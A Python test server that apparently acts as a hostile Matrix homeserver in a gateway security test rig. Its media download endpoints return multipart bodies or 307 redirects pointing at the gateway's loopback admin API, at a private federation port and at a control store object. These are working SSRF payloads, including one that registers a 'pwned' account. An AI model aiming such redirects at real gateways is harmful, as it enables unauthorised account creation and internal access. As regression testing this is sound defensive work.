#!/usr/bin/env python3
"""A hostile Matrix server's media endpoints for the media block
(tests/matrix/media.sh, AUDIT-A A1), run in the rig's client container
as store.test:PORT under store.test's certificate (so the gateway's
verified TLS takes it): mxc://store.test:PORT/ID downloads answer

  ssrf      the spec's multipart whose second part is a Location to the
            gateway's own admin API on the loopback (a registration)
  ssrfread  the same to the admin API's status, which the loopback once
            read with no credentials and the API now refuses without the
            admin's token (the old gateway put its answer in the store and
            gave ann the link)
  ssrfold   M_UNRECOGNIZED, then the legacy endpoint's 307 to the same
  private   a Location to an https address in the rig's private network
            (synapse.test's federation port)
  store     a Location to an object in the rig's upload store, which the
            gateway may follow (it is the operator's store): the control

and log every request to stderr. At start it puts that object in the store.

  evil.py PORT CERT KEY
"""

import json, ssl, sys, urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

API = "http://127.0.0.1:5280/api/register?user=%s&host=another.test&password=pwned-pass"
STORE_OBJ = "https://store.test:9443/files/evil/ok.txt"
LOCATIONS = {
    "ssrf": API % "pwned",
    "ssrfread": "http://127.0.0.1:5280/api/status",
    "private": "https://synapse.test:8448/_matrix/key/v2/server",
    "store": STORE_OBJ,
}


class Evil(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def do_GET(self):
        path = self.path.split("?")[0]
        parts = path.split("/")
        if path.startswith("/_matrix/federation/v1/media/download/"):
            media = parts[-1]
            if media in LOCATIONS:
                b = "evilboundary"
                body = ("--%s\r\nContent-Type: application/json\r\n\r\n{}\r\n"
                        "--%s\r\nLocation: %s\r\n\r\n\r\n--%s--\r\n" % (b, b, LOCATIONS[media], b)).encode()
                return self.answer(200, body, "multipart/mixed; boundary=%s" % b)
            return self.answer(404, json.dumps({"errcode": "M_UNRECOGNIZED"}).encode(), "application/json")
        if path.startswith("/_matrix/media/v3/download/") and parts[-1] == "ssrfold":
            self.send_response(307)
            self.send_header("Location", API % "pwned2")
            self.send_header("Content-Length", "0")
            self.end_headers()
            return
        self.answer(404, json.dumps({"errcode": "M_NOT_FOUND"}).encode(), "application/json")

    def answer(self, code, body, mime):
        self.send_response(code)
        self.send_header("Content-Type", mime)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, fmt, *args):
        sys.stderr.write("evil: %s\n" % (fmt % args))
        sys.stderr.flush()


if __name__ == "__main__":
    req = urllib.request.Request(STORE_OBJ, data=b"fine", method="PUT", headers={"Content-Type": "text/plain"})
    urllib.request.urlopen(req, timeout=30).read()
    srv = ThreadingHTTPServer(("0.0.0.0", int(sys.argv[1])), Evil)
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.load_cert_chain(sys.argv[2], sys.argv[3])
    srv.socket = ctx.wrap_socket(srv.socket, server_side=True)
    srv.serve_forever()
